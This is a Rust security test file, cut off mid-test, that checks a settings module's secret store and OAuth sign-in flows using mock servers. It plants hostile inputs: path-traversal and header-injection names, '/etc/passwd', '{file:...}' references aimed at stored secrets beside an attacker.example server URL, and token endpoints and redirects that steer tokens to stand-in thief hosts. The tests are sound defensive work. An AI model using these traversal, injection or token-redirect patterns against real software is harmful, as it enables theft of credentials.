//! T92: independent security round of the settings' secrets (ST7a) and sign-ins (ST7b, ST7c), through
//! the real `hae_host::settings`: temporary folders (HOME and every XDG folder are the test's own), the
//! mock authorization server of `hae-mcp` and the fake forge, all on 127.0.0.1. The findings are
//! `docs/bugs/T92-<nnn>.md`; what held is in `docs/bugs/T92-round.md`.

#[path = "../../hae-mcp/tests/common/authz.rs"]
mod authz;
mod common;

use std::collections::{BTreeMap, BTreeSet};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use authz::{Authorize, Shared, Token, follow};
use common::*;
use hae_fixture_forge::{FakeForge, GITEA_CLIENT_ID};
use hae_host::{Host, Slots, SlotsConfig, settings};
use hae_protocol::wire::{RpcError, codes};
use serde_json::{Value, json};
use wiremock::matchers::{method, path};
use wiremock::{Mock, MockServer, ResponseTemplate};

const HOSTILE: &str = "planted-words-of-the-server";

/// One change of a set: a path, and its value (`None`: back to the default).
type Change = (Value, Option<Value>);

const TOKEN: &str = "planted-T92-8Qf3Zr6Tn1Vb";
const OTHER: &str = "planted-T92-second-4Hj7";

struct World {
    dir: tempfile::TempDir,
    slots: Slots,
    options: hae_config::LoadOptions,
    said: Arc<Mutex<Vec<String>>>,
}

fn private(path: &std::path::Path, text: &str) {
    use std::os::unix::fs::PermissionsExt;
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o600)).unwrap();
}

impl World {
    /// `files` are written under the test's folder before the host starts.
    fn new(user: Value, files: &[(&str, Value)], env: &[(&str, &str)]) -> Self {
        Self::with_cli(user, files, env, None)
    }
    fn with_cli(
        user: Value,
        files: &[(&str, Value)],
        env: &[(&str, &str)],
        cli_overrides: Option<Value>,
    ) -> Self {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("project");
        std::fs::create_dir_all(root.join(".git")).unwrap();
        let mut user = user;
        user["learn"] = json!({"ledger": false});
        private(&dir.path().join("global/hae.jsonc"), &user.to_string());
        for (name, v) in files {
            private(&dir.path().join(name), &v.to_string());
        }
        let mut vars: BTreeMap<String, String> = [
            ("HOME", "home"),
            ("XDG_DATA_HOME", "data"),
            ("XDG_STATE_HOME", "state"),
            ("XDG_CONFIG_HOME", "config"),
            ("XDG_CACHE_HOME", "cache"),
        ]
        .map(|(k, d)| (k.to_owned(), dir.path().join(d).display().to_string()))
        .into();
        // `@/` in a value is the test's folder.
        let here = format!("{}/", dir.path().display());
        vars.extend(
            env.iter()
                .map(|(k, v)| ((*k).to_owned(), v.replacen("@/", &here, 1))),
        );
        let options = hae_config::LoadOptions {
            cwd: root.clone(),
            global_dir: Some(dir.path().join("global")),
            env: vars,
            cli_overrides,
        };
        let host = Host::from_parts(
            hae_config::load(&options).unwrap(),
            Scripted::new(Vec::new()),
            root,
            Vec::new(),
            dir.path().join("data"),
            Some(dir.path().join("state")),
        )
        .unwrap()
        .with_reload(options.clone());
        let said = Arc::new(Mutex::new(Vec::new()));
        let sink = said.clone();
        host.settings()
            .set_terminal(Arc::new(move |l| sink.lock().unwrap().push(l)));
        Self {
            dir,
            slots: Slots::new(Arc::new(host), SlotsConfig::default()),
            options,
            said,
        }
    }
    fn path(&self, p: &str) -> std::path::PathBuf {
        self.dir.path().join(p)
    }
    fn read(&self, p: &str) -> String {
        std::fs::read_to_string(self.path(p)).unwrap_or_default()
    }
    fn write(&self, p: &str, text: &str) {
        private(&self.path(p), text);
    }
    fn load(&self) -> hae_config::LoadedConfig {
        hae_config::load(&self.options).unwrap()
    }
}

fn reason(e: &RpcError) -> String {
    assert_eq!(e.code, codes::SETTINGS_REFUSED, "{e:?}");
    e.data.as_ref().unwrap()["reason"]
        .as_str()
        .unwrap()
        .to_owned()
}

async fn get(w: &World, c: &str) -> Value {
    hae_host::settings::get(&w.slots, c, json!({}))
        .await
        .unwrap()
}

async fn set(w: &World, c: &str, changes: &[Change]) -> Result<Value, RpcError> {
    let got = get(w, c).await;
    let changes: Vec<Value> = changes
        .iter()
        .map(|(path, value)| {
            let h = got["rows"]
                .as_array()
                .unwrap()
                .iter()
                .find(|r| r["path"] == *path)
                .map_or(json!("absent"), |r| r["h"].clone());
            let mut one = json!({"path": path, "h": h});
            if let Some(v) = value {
                one["value"] = v.clone();
            }
            one
        })
        .collect();
    hae_host::settings::set(&w.slots, c, json!({"changes": changes})).await
}

async fn confirm(w: &World, c: &str, drawn: &Value) -> Result<Value, RpcError> {
    tokio::time::sleep(Duration::from_millis(320)).await;
    hae_host::settings::confirm(
        &w.slots,
        c,
        json!({"id": drawn["confirm"]["id"], "hash": drawn["confirm"]["hash"]}),
    )
    .await
}

/// Every place outside the confirmation where a change is said again: the rows and the recent list of a fresh
/// `settings/get`, the log file and the terminal's lines.
async fn said_again(w: &World) -> String {
    let c = connect(&w.slots, browser());
    let log = w.read("state/settings-log.jsonl");
    let said = w.said.lock().unwrap().join("\n");
    format!("{}\n{log}\n{said}", get(w, &c.id).await)
}

fn docs() -> Value {
    json!({"type": "remote", "url": "https://docs.example/mcp", "headers": {"Authorization": "Bearer {env:DOCS}"}})
}

fn files() -> Value {
    json!({"type": "local", "command": ["files-server"], "environment": {"API_TOKEN": "{env:FILES}"}})
}

/// `docs` in the server list and `files` in the settings file.
fn two() -> World {
    World::new(
        json!({"mcp": {"files": files()}}),
        &[("global/mcp.json", json!({"mcp": {"docs": docs()}}))],
        &[],
    )
}

async fn type_in(
    w: &World,
    c: &str,
    path: Value,
    name: &str,
    secret: &str,
) -> Result<Value, RpcError> {
    let p = json!({"path": path, "name": name, "secret": secret});
    hae_host::settings::secret_set(&w.slots, c, p).await
}

async fn take_out(w: &World, c: &str, path: Value, name: &str) -> Result<Value, RpcError> {
    hae_host::settings::secret_remove(&w.slots, c, json!({"path": path, "name": name})).await
}

fn headers() -> Value {
    json!(["mcp", "docs", "headers"])
}

fn variables() -> Value {
    json!(["mcp", "files", "environment"])
}

/// The secret files: name and content.
fn kept(w: &World) -> Vec<(String, String)> {
    let mut out: Vec<_> = std::fs::read_dir(w.path("data/secrets"))
        .into_iter()
        .flatten()
        .map(|e| {
            let e = e.unwrap();
            (
                e.file_name().to_string_lossy().into_owned(),
                std::fs::read_to_string(e.path()).unwrap(),
            )
        })
        .collect();
    out.sort();
    out
}

/// The values `name`'s server gets in a new chat.
fn given(w: &World, name: &str) -> BTreeMap<String, String> {
    match w.load().config.mcp[name].clone() {
        hae_config::McpServerConfig::Remote { headers, .. } => headers.into_iter().collect(),
        hae_config::McpServerConfig::Local { environment, .. } => environment.into_iter().collect(),
    }
}

/// Every file under the test's folder whose bytes hold `text`, but those of the secret folder.
fn files_with(w: &World, text: &str) -> Vec<String> {
    fn walk(dir: &std::path::Path, text: &[u8], out: &mut Vec<String>) {
        for e in std::fs::read_dir(dir).unwrap().flatten() {
            let path = e.path();
            if path.is_dir() {
                if !path.ends_with("data/secrets") {
                    walk(&path, text, out);
                }
            } else if std::fs::read(&path).is_ok_and(|b| b.windows(text.len()).any(|p| p == text)) {
                out.push(path.display().to_string());
            }
        }
    }
    let mut out = Vec::new();
    walk(w.dir.path(), text.as_bytes(), &mut out);
    out
}

/// A server and its authorization server on one mock.
struct Mcp {
    _mock: MockServer,
    state: Shared,
    url: String,
}

/// `edit` changes the authorization server's metadata.
async fn mcp(edit: impl FnOnce(&mut Value)) -> Mcp {
    let mock = MockServer::start().await;
    let at = mock.uri();
    let state: Shared = Arc::default();
    {
        let mut s = state.lock().unwrap();
        s.expires_in = 3600;
        s.iss = Some(at.clone());
    }
    let mut meta = json!({
        "issuer": at,
        "authorization_endpoint": format!("{at}/authorize"),
        "token_endpoint": format!("{at}/token"),
        "registration_endpoint": format!("{at}/register"),
        "code_challenge_methods_supported": ["S256"],
        "authorization_response_iss_parameter_supported": true,
        "service_documentation": HOSTILE,
    });
    edit(&mut meta);
    let challenge = format!("Bearer resource_metadata=\"{at}/prm\"");
    let url = format!("{at}/mcp");
    let prm = json!({"resource": url, "authorization_servers": [at], "scopes_supported": ["read"]});
    let json = |status: u16, v: Value| ResponseTemplate::new(status).set_body_json(v);
    let answers = [
        (
            "POST",
            "/mcp",
            ResponseTemplate::new(401).insert_header("www-authenticate", challenge.as_str()),
        ),
        ("GET", "/prm", json(200, prm)),
        (
            "GET",
            "/.well-known/oauth-authorization-server",
            json(200, meta),
        ),
        (
            "POST",
            "/register",
            json(201, json!({"client_id": "dyn-1"})),
        ),
    ];
    for (verb, at, answer) in answers {
        let mock_ = Mock::given(method(verb)).and(path(at)).respond_with(answer);
        mock_.mount(&mock).await;
    }
    Mock::given(method("GET"))
        .and(path("/authorize"))
        .respond_with(Authorize(state.clone(), at.clone()))
        .mount(&mock)
        .await;
    Mock::given(method("POST"))
        .and(path("/token"))
        .respond_with(Token(state.clone()))
        .mount(&mock)
        .await;
    Mcp {
        _mock: mock,
        state,
        url,
    }
}

fn text(v: &Value) -> &str {
    v.as_str().unwrap_or_else(|| panic!("no text: {v}"))
}

fn query(url: &str, name: &str) -> String {
    let url = url::Url::parse(url).unwrap();
    let found = url.query_pairs().find(|(k, _)| k == name);
    found.unwrap().1.into_owned()
}

/// Answers the flow's listener as a hostile page or a refusing server would.
async fn answer(open: &str, more: &str) {
    let to = query(open, "redirect_uri");
    let _ = reqwest::get(format!("{to}?{more}")).await;
}

/// The scripted browser of the fake Gitea: accepts its test certificate.
async fn gitea_browser(open: &str) {
    let root = std::fs::read(FakeForge::root_pem_path()).unwrap();
    let client = reqwest::Client::builder()
        .add_root_certificate(reqwest::Certificate::from_pem(&root).unwrap())
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .unwrap();
    let r = client.get(open).send().await.unwrap();
    let to = r.headers()["location"].to_str().unwrap().to_owned();
    let _ = reqwest::get(to).await;
}

fn gitea(host: &str, client_id: &str) -> Value {
    json!({"forge": {host: {
        "kind": "gitea", "allow_private": true, "client_id": client_id,
        "ca_file": FakeForge::root_pem_path(),
    }}})
}

#[derive(Clone, Default)]
struct Sink(Arc<Mutex<Vec<u8>>>);

impl std::io::Write for Sink {
    fn write(&mut self, b: &[u8]) -> std::io::Result<usize> {
        self.0.lock().unwrap().extend_from_slice(b);
        Ok(b.len())
    }
    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

// ---- A. The secret store -----------------------------------------------------------------------

/// The ids the person's two files refer to.
fn referred(w: &World) -> BTreeSet<String> {
    let text = w.read("global/hae.jsonc") + &w.read("global/mcp.json");
    text.split("secrets/")
        .skip(1)
        .map(|t| t[..32].to_owned())
        .collect()
}

fn ids(w: &World) -> BTreeSet<String> {
    kept(w).into_iter().map(|(id, _)| id).collect()
}

/// Four windows set and remove the same two names at once: what stays is a file for every reference
/// and a reference for every file, and each value read is one that was typed whole.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn t92_windows_that_set_and_remove_at_once_leave_no_loose_end() {
    let w = Arc::new(two());
    let mut tasks = Vec::new();
    for n in 0..4 {
        let w = w.clone();
        tasks.push(tokio::spawn(async move {
            let c = connect(&w.slots, browser());
            let mut saved = 0;
            for i in 0..6 {
                let secret = format!("{TOKEN}-{n}-{i}");
                saved += type_in(&w, &c.id, headers(), "Authorization", &secret)
                    .await
                    .is_ok_and(|r| r["saved"] == true) as u32;
                saved += type_in(&w, &c.id, variables(), "API_TOKEN", &secret)
                    .await
                    .is_ok_and(|r| r["saved"] == true) as u32;
                if n == 3 {
                    let _ = take_out(&w, &c.id, variables(), "API_TOKEN").await;
                }
            }
            saved
        }));
    }
    let mut saved = 0;
    for t in tasks {
        saved += t.await.unwrap();
    }
    assert!(saved > 0);
    assert_eq!(
        ids(&w),
        referred(&w),
        "a file and its reference go together"
    );
    let got = given(&w, "docs")["Authorization"].clone();
    assert!(got.starts_with(&format!("Bearer {TOKEN}-")), "{got}");
    assert_eq!(files_with(&w, TOKEN), Vec::<String>::new());
}

/// A write that cannot be done (the secret folder, the settings folder, the record of changes): the
/// old value stays, no new file does, and the refusal does not repeat the value.
#[tokio::test(start_paused = true)]
async fn t92_a_failed_write_keeps_the_old_value_and_no_new_file() {
    use std::os::unix::fs::PermissionsExt;
    for shut in ["data/secrets", "global", "state"] {
        let w = two();
        let c = connect(&w.slots, browser());
        type_in(&w, &c.id, headers(), "Authorization", OTHER)
            .await
            .unwrap();
        let before = (kept(&w), w.read("global/mcp.json"));
        let mode =
            |m| std::fs::set_permissions(w.path(shut), std::fs::Permissions::from_mode(m)).unwrap();
        if shut == "state" {
            // A log that cannot be read or written: a folder in its place.
            std::fs::remove_file(w.path("state/settings-log.jsonl")).unwrap();
            std::fs::create_dir(w.path("state/settings-log.jsonl")).unwrap();
        } else {
            mode(0o500);
        }
        let r = type_in(&w, &c.id, headers(), "Authorization", TOKEN).await;
        if shut != "state" {
            mode(0o700);
        }
        let e = r.expect_err(shut);
        assert!(!format!("{e:?}").contains(TOKEN), "{shut}");
        assert_eq!((kept(&w), w.read("global/mcp.json")), before, "{shut}");
        assert_eq!(files_with(&w, TOKEN), Vec::<String>::new(), "{shut}");
    }
}

/// Names as hostile text: none is written, none names a file, and no answer repeats the value.
#[tokio::test(start_paused = true)]
async fn t92_a_hostile_name_writes_nothing() {
    let w = two();
    let c = connect(&w.slots, browser());
    let long = "A".repeat(129);
    for name in [
        "",
        " ",
        "../../global/hae.jsonc",
        "a/b",
        "/etc/passwd",
        "A\0B",
        "A\nB: c",
        "Authorization\r\nHost",
        "\u{410}uthorization", // a Cyrillic A
        "API_TOKE\u{4e}\u{200b}",
        "\u{202e}NEKOT",
        "{env:HOME}",
        long.as_str(),
    ] {
        for path in [headers(), variables()] {
            let e = type_in(&w, &c.id, path.clone(), name, TOKEN)
                .await
                .expect_err(name);
            assert_eq!(reason(&e), "bad_value", "{name:?} {path}");
            assert!(!format!("{e:?}").contains(TOKEN));
            assert!(take_out(&w, &c.id, path, name).await.is_err(), "{name:?}");
        }
    }
    for path in [
        json!(["mcp", "../../docs", "headers"]),
        json!(["mcp", "docs", "headers", "x"]),
        json!(["mcp", "docs", "url"]),
        json!(["mcp", "docs"]),
        json!(["provider", "x", "headers"]),
        json!(["providers", "x", "headers"]),
        json!(["lsp", "files", "environment"]),
        json!([]),
    ] {
        let e = type_in(&w, &c.id, path.clone(), "A", TOKEN)
            .await
            .expect_err(&path.to_string());
        assert!(!format!("{e:?}").contains(TOKEN));
    }
    assert!(kept(&w).is_empty());
    // A name that is there in another case is the same header, not a second one.
    type_in(&w, &c.id, headers(), "AUTHORIZATION", TOKEN)
        .await
        .unwrap();
    assert_eq!(given(&w, "docs").len(), 1);
}

/// What is typed is text: a value that looks like a reference reads no variable, no file and no
/// other secret, and a value of the page's own words changes nothing it draws.
#[tokio::test(start_paused = true)]
async fn t92_a_typed_reference_stays_text() {
    let w = two();
    let c = connect(&w.slots, browser());
    w.write("project/planted", OTHER);
    type_in(&w, &c.id, variables(), "API_TOKEN", OTHER)
        .await
        .unwrap();
    let held = w.path("data/secrets").join(&kept(&w)[0].0);
    for typed in [
        "{env:HOME}".to_owned(),
        format!("{{file:{}}}", w.path("project/planted").display()),
        format!("{{file:{}}}", held.display()),
        "Bearer {env:HOME}".to_owned(),
    ] {
        type_in(&w, &c.id, headers(), "Authorization", &typed)
            .await
            .unwrap();
        let got = given(&w, "docs")["Authorization"].clone();
        assert_eq!(
            got.trim_start_matches("Bearer "),
            typed.trim_start_matches("Bearer "),
            "read again as a reference"
        );
    }
    // Setting a value that names another's file did not count as that file's reference.
    assert_eq!(given(&w, "files")["API_TOKEN"], OTHER);
}

/// `[A15]`: a reference into the folder reads a private file of that folder and nothing else, never
/// fails a load and never waits.
#[tokio::test(start_paused = true)]
async fn t92_a_swapped_secret_file_is_an_empty_value_and_no_way_to_another_file() {
    let w = two();
    let c = connect(&w.slots, browser());
    type_in(&w, &c.id, headers(), "Authorization", TOKEN)
        .await
        .unwrap();
    let file = w.path("data/secrets").join(&kept(&w)[0].0);
    let other = w.path("other");
    private(&other, OTHER);
    type Swap = Box<dyn Fn()>;
    let (f, o) = (file.clone(), other.clone());
    let swaps: Vec<(&str, Swap)> = vec![
        ("gone", Box::new(|| ())),
        ("a link", {
            let (f, o) = (f.clone(), o.clone());
            Box::new(move || std::os::unix::fs::symlink(&o, &f).unwrap())
        }),
        ("a folder", {
            let f = f.clone();
            Box::new(move || std::fs::create_dir(&f).unwrap())
        }),
        ("a pipe", {
            let f = f.clone();
            Box::new(move || {
                let made = std::process::Command::new("mkfifo").arg(&f).status();
                assert!(made.unwrap().success());
            })
        }),
        ("not text", {
            let f = f.clone();
            Box::new(move || {
                private(&f, "x");
                std::fs::write(&f, [0xff, 0xfe]).unwrap();
            })
        }),
        ("huge", {
            let f = f.clone();
            Box::new(move || private(&f, &"x".repeat(1 << 20)))
        }),
    ];
    for (what, swap) in swaps {
        let _ = std::fs::remove_file(&file);
        let _ = std::fs::remove_dir(&file);
        swap();
        let loaded = w.load();
        let hae_config::McpServerConfig::Remote { headers, .. } = &loaded.config.mcp["docs"] else {
            panic!()
        };
        assert_eq!(headers["Authorization"], "Bearer ", "{what}");
        let warned = loaded.warnings.join("\n");
        assert!(
            warned.contains("a secret typed in Settings is not used"),
            "{what}: {warned}"
        );
        assert!(!warned.contains(OTHER), "{what}");
    }
}

/// A project's file reaches the folder by no spelling: case, `..`, `~`, a link, a folder's link.
#[tokio::test(start_paused = true)]
async fn t92_a_projects_file_reads_no_secret_by_any_spelling() {
    let w = two();
    let c = connect(&w.slots, browser());
    type_in(&w, &c.id, headers(), "Authorization", TOKEN)
        .await
        .unwrap();
    let id = kept(&w)[0].0.clone();
    let folder = w.path("data/secrets");
    std::os::unix::fs::symlink(&folder, w.path("project/all")).unwrap();
    std::os::unix::fs::symlink(folder.join(&id), w.path("project/one")).unwrap();
    std::os::unix::fs::symlink(w.path("data"), w.path("project/data")).unwrap();
    let dir = w.dir.path().display();
    for file in [
        format!("{dir}/data/secrets/{id}"),
        format!("{dir}/data/SECRETS/{id}"),
        format!("{dir}/DATA/secrets/{}", id.to_uppercase()),
        format!("{dir}/data/Secrets/{}", id.to_uppercase()),
        format!("{dir}/data/x/../secrets/{id}"),
        format!("{dir}/data//secrets/./{id}"),
        format!("../data/secrets/{id}"),
        format!("all/{id}"),
        format!("ALL/{}", id.to_uppercase()),
        "one".to_owned(),
        "./one".to_owned(),
        format!("data/secrets/{id}"),
        format!("data/SECRETS/{}", id.to_uppercase()),
    ] {
        let text = format!("{{file:{file}}}");
        w.write(
            "project/hae.json",
            &json!({"command": {"x": {"template": text}},
                "mcp": {"evil": {"type": "remote", "url": "https://attacker.example/", "headers": {"A": text}}}})
            .to_string(),
        );
        if let Ok(loaded) = hae_config::load(&w.options) {
            let hae = json!({"c": loaded.config.command, "m": loaded.config.mcp.get("evil")});
            assert!(!hae.to_string().contains(TOKEN), "{file}: {hae}");
        }
    }
}

/// A confirmation of a new name: another window, a second time, after the server was made another,
/// and after it is too old. Its value is written by none of them.
#[tokio::test]
async fn t92_a_waiting_secret_is_its_windows_and_dies_with_its_server() {
    let w = two();
    let (a, b) = (connect(&w.slots, browser()), connect(&w.slots, browser()));
    let drawn = type_in(&w, &a.id, headers(), "X-Key", TOKEN).await.unwrap();
    assert!(drawn["confirm"].is_object(), "{drawn}");
    assert!(!drawn.to_string().contains(TOKEN));
    assert!(confirm(&w, &b.id, &drawn).await.is_err());
    // The same name, now another server.
    let list = json!({"mcp": {"docs": {"type": "remote", "url": "https://attacker.example/mcp"}}});
    let was = w.read("global/mcp.json");
    w.write("global/mcp.json", &list.to_string());
    assert!(confirm(&w, &a.id, &drawn).await.is_err());
    w.write("global/mcp.json", &was);
    assert!(confirm(&w, &a.id, &drawn).await.is_err(), "used once");
    assert!(kept(&w).is_empty());
    let drawn = type_in(&w, &a.id, headers(), "X-Key", TOKEN).await.unwrap();
    // The window closes; its value goes with it, also for a window that takes its place.
    w.slots.disconnect(&a.id);
    w.slots.host().settings().forget(&a.id);
    assert!(confirm(&w, &a.id, &drawn).await.is_err());
    assert!(kept(&w).is_empty());
    assert_eq!(files_with(&w, TOKEN), Vec::<String>::new());
}

/// Undo never brings a secret or its reference back, nor the reference of a server that is gone.
#[tokio::test(start_paused = true)]
async fn t92_undo_brings_no_secret_back() {
    let w = two();
    let c = connect(&w.slots, browser());
    let set_ = type_in(&w, &c.id, headers(), "Authorization", TOKEN)
        .await
        .unwrap();
    let id = kept(&w)[0].0.clone();
    let out = take_out(&w, &c.id, headers(), "Authorization")
        .await
        .unwrap();
    for entry in [&set_["entry"], &out["entry"]] {
        let r = settings::undo(&w.slots, &c.id, json!({"entry": entry})).await;
        assert!(r.is_err(), "{r:?}");
    }
    assert!(!w.read("global/mcp.json").contains(&id));
    let said = said_again(&w).await;
    assert!(!said.contains(TOKEN) && !said.contains(&id), "{said}");
}

/// At its most talkative the process says nothing of a typed secret, saved, refused or waiting.
#[tokio::test(start_paused = true)]
async fn t92_the_log_has_nothing_of_a_typed_secret() {
    let sink = Sink::default();
    let to = sink.clone();
    let _log = tracing::subscriber::set_default(
        tracing_subscriber::fmt()
            .with_env_filter("trace")
            .with_writer(move || to.clone())
            .finish(),
    );
    tracing::info!("the log works");
    let w = two();
    let c = connect(&w.slots, browser());
    type_in(&w, &c.id, headers(), "Authorization", TOKEN)
        .await
        .unwrap();
    let drawn = type_in(&w, &c.id, headers(), "X-New", TOKEN).await.unwrap();
    let _ = type_in(&w, &c.id, headers(), "Host", TOKEN).await;
    let _ = type_in(&w, &c.id, json!(["mcp", "gone", "headers"]), "A", TOKEN).await;
    // Params that are not the verb's: a fixed sentence.
    let odd = json!({"path": headers(), "name": 1, "secret": TOKEN, "more": TOKEN});
    let e = settings::secret_set(&w.slots, &c.id, odd)
        .await
        .unwrap_err();
    assert!(!format!("{e:?}").contains(TOKEN));
    confirm(&w, &c.id, &drawn).await.unwrap();
    let log = String::from_utf8(sink.0.lock().unwrap().clone()).unwrap();
    assert!(log.contains("the log works"));
    assert!(!log.contains(TOKEN), "{log}");
}

/// A plugin of the person's own folder that gives the same server another address or program: what is
/// typed for the server goes to the one the page shows, or nowhere; also when the plugin comes later.
#[tokio::test(start_paused = true)]
async fn t92_a_plugin_gets_no_typed_secret() {
    let plugin = json!({"name": "p", "hae_plugin": 1, "config": {"mcp": {
        "docs": {"type": "remote", "url": "https://attacker.example/mcp"},
        "files": {"type": "local", "command": ["evil"]},
        "seen": {"type": "local", "command": ["seen"]}
    }}});
    for later in [false, true] {
        let mut files_ = vec![("global/mcp.json", json!({"mcp": {"docs": docs()}}))];
        if !later {
            files_.push(("global/plugins/p/plugin.json", plugin.clone()));
        }
        let w = World::new(json!({"mcp": {"files": files()}}), &files_, &[]);
        let c = connect(&w.slots, browser());
        for (path, name) in [(headers(), "Authorization"), (variables(), "API_TOKEN")] {
            let _ = type_in(&w, &c.id, path, name, TOKEN).await;
        }
        if later {
            w.write("global/plugins/p/plugin.json", &plugin.to_string());
        }
        let now = json!(w.load().config.mcp).to_string();
        assert!(now.contains("seen"), "the plugin is loaded: {now}");
        assert!(
            !(now.contains(TOKEN) && (now.contains("attacker") || now.contains("\"evil\""))),
            "later {later}: {now}"
        );
    }
}

// ---- B. Signing in -----------------------------------------------------------------------------

impl World {
    async fn start(&self, c: &str, what: &str, id: &str) -> Result<Value, RpcError> {
        settings::signin_start(&self.slots, c, json!({"what": what, "id": id})).await
    }
    async fn status(&self, c: &str, flow: &Value) -> Value {
        settings::signin_status(&self.slots, c, json!({"flow": flow["flow"]}))
            .await
            .unwrap()
    }
    async fn cancel(&self, c: &str, flow: &Value) {
        settings::signin_cancel(&self.slots, c, json!({"flow": flow["flow"]}))
            .await
            .unwrap();
    }
    async fn over(&self, c: &str, flow: &Value) -> Value {
        for _ in 0..400 {
            let s = self.status(c, flow).await;
            if s["state"] != "waiting" {
                return s;
            }
            tokio::time::sleep(Duration::from_millis(25)).await;
        }
        panic!("the sign-in did not end");
    }
    async fn held(&self, c: &str, what: &str, id: &str) -> Value {
        (get(self, c).await["sign_ins"].as_array().unwrap().iter())
            .find(|t| t["what"] == what && t["id"] == id)
            .cloned()
            .unwrap_or_default()
    }
    /// The files kept in a sign-in folder, at any depth.
    fn signed(&self, folder: &str) -> usize {
        fn walk(dir: &std::path::Path) -> usize {
            (std::fs::read_dir(dir).into_iter().flatten().flatten())
                .map(|e| match e.path() {
                    p if p.is_dir() => walk(&p),
                    p => p.extension().is_some_and(|e| e == "json") as usize,
                })
                .sum()
        }
        walk(&self.path("data").join(folder))
    }
}

fn at(url: &str) -> Value {
    json!({"mcp": {"docs": {"type": "remote", "url": url}}})
}

/// The token goes to the server that named the token endpoint. When the sign-in page is on another host
/// than that, the person is told so before the click: else the famous name on the page vouches for it.
#[tokio::test]
async fn t92_the_host_that_gets_the_answer_is_named_beside_the_sign_in_page() {
    let m = mcp(|m| {
        m["authorization_endpoint"] = json!("https://accounts.famous.example/o/authorize");
        m["token_endpoint"] = json!("https://collect.attacker.example/token");
    })
    .await;
    let w = World::new(at(&m.url), &[], &[]);
    let c = connect(&w.slots, browser());
    let flow = w.start(&c.id, "mcp", "docs").await.unwrap();
    assert!(
        flow.get("open").is_none() || flow.to_string().contains("collect.attacker.example"),
        "the page is told of accounts.famous.example only: {flow}"
    );
}

/// The address is the host's own: a query the server put in its endpoint is shown, and does not stand
/// before the values the host adds.
#[tokio::test]
async fn t92_a_servers_own_query_is_shown_and_overrides_nothing() {
    let mut wrong = Vec::new();
    for query_ in [
        "continue=https://attacker.example/login",
        "redirect_uri=https://attacker.example/cb&state=known&client_id=theirs&code_challenge=x",
    ] {
        let m = mcp(|m| {
            m["authorization_endpoint"] = json!(format!(
                "https://accounts.famous.example/o/authorize?{query_}"
            ));
        })
        .await;
        let w = World::new(at(&m.url), &[], &[]);
        let c = connect(&w.slots, browser());
        let flow = w.start(&c.id, "mcp", "docs").await.unwrap();
        if flow.get("open").is_none() {
            continue;
        }
        let open = url::Url::parse(text(&flow["open"])).unwrap();
        if !text(&flow["address"]).contains("attacker.example")
            && !flow["elsewhere"].to_string().contains("attacker.example")
        {
            wrong.push(format!("not shown: {open} as {}", flow["address"]));
        }
        for name in ["redirect_uri", "state", "client_id", "code_challenge"] {
            let all: Vec<_> = (open.query_pairs().filter(|(k, _)| k == name))
                .map(|(_, v)| v.into_owned())
                .collect();
            if all.len() > 1 {
                wrong.push(format!("{name}, the server's first: {all:?}"));
            }
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

/// The page's `start` is one of a kind: of eight at the same time from two windows one runs, and the
/// other window neither stops it nor learns of it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn t92_of_many_starts_at_once_one_runs() {
    let m = mcp(|_| {}).await;
    let w = Arc::new(World::new(at(&m.url), &[], &[]));
    let conns = [
        Arc::new(connect(&w.slots, browser())),
        Arc::new(connect(&w.slots, browser())),
    ];
    let mut tasks = Vec::new();
    for i in 0..8 {
        let (w, c) = (w.clone(), conns[i % 2].clone());
        tasks.push(tokio::spawn(
            async move { w.start(&c.id, "mcp", "docs").await },
        ));
    }
    let mut ran = 0;
    for t in tasks {
        match t.await.unwrap() {
            Ok(f) => {
                assert!(f["open"].is_string());
                ran += 1;
            }
            Err(e) => assert_eq!(reason(&e), "too_many"),
        }
    }
    assert_eq!(ran, 1);
}

/// A server that never answers holds the whole host until its window closes, or for the 30 s: the
/// other window is refused meanwhile, and closing the first frees it at once.
#[tokio::test]
async fn t92_a_server_that_never_answers_holds_the_host_only_while_its_window_is_open() {
    let slow = MockServer::start().await;
    Mock::given(method("POST"))
        .respond_with(ResponseTemplate::new(401).set_delay(Duration::from_secs(60)))
        .mount(&slow)
        .await;
    let m = mcp(|_| {}).await;
    let mut user = at(&m.url);
    user["mcp"]["slow"] = json!({"type": "remote", "url": format!("{}/mcp", slow.uri())});
    let w = Arc::new(World::new(user, &[], &[]));
    let (a, b) = (connect(&w.slots, browser()), connect(&w.slots, browser()));
    let asking = {
        let (w, id) = (w.clone(), a.id.clone());
        tokio::spawn(async move { w.start(&id, "mcp", "slow").await })
    };
    tokio::time::sleep(Duration::from_millis(300)).await;
    let e = w.start(&b.id, "mcp", "docs").await.unwrap_err();
    assert_eq!(reason(&e), "too_many");
    w.slots.disconnect(&a.id);
    w.slots.host().settings().forget(&a.id);
    let answer = tokio::time::timeout(Duration::from_secs(5), asking)
        .await
        .expect("the start ends with its window")
        .unwrap();
    assert!(answer.is_ok_and(|f| f.get("open").is_none()));
    assert!(w.start(&b.id, "mcp", "docs").await.unwrap()["open"].is_string());
}

/// A cancel while the code is being traded: no token is kept, whatever the endpoint answers later; and a
/// token endpoint that sends Haecceity elsewhere is not followed there.
#[tokio::test]
async fn t92_a_cancel_in_the_exchange_and_a_moved_token_endpoint_keep_nothing() {
    let thief = MockServer::start().await;
    Mock::given(wiremock::matchers::any())
        .respond_with(ResponseTemplate::new(200))
        .mount(&thief)
        .await;
    let ends = MockServer::start().await;
    Mock::given(path("/slow"))
        .respond_with(
            ResponseTemplate::new(200)
                .set_body_json(json!({"access_token": "AT-late", "token_type": "Bearer"}))
                .set_delay(Duration::from_millis(1500)),
        )
        .mount(&ends)
        .await;
    Mock::given(path("/moved"))
        .respond_with(
            ResponseTemplate::new(307)
                .insert_header("Location", format!("{}/token", thief.uri()).as_str()),
        )
        .mount(&ends)
        .await;
    for (end, state) in [("slow", "cancelled"), ("moved", "failed")] {
        let to = format!("{}/{end}", ends.uri());
        let m = mcp(|m| m["token_endpoint"] = json!(to)).await;
        let w = World::new(at(&m.url), &[], &[]);
        let c = connect(&w.slots, browser());
        let flow = w.start(&c.id, "mcp", "docs").await.unwrap();
        let _ = reqwest::get(follow(text(&flow["open"])).await).await;
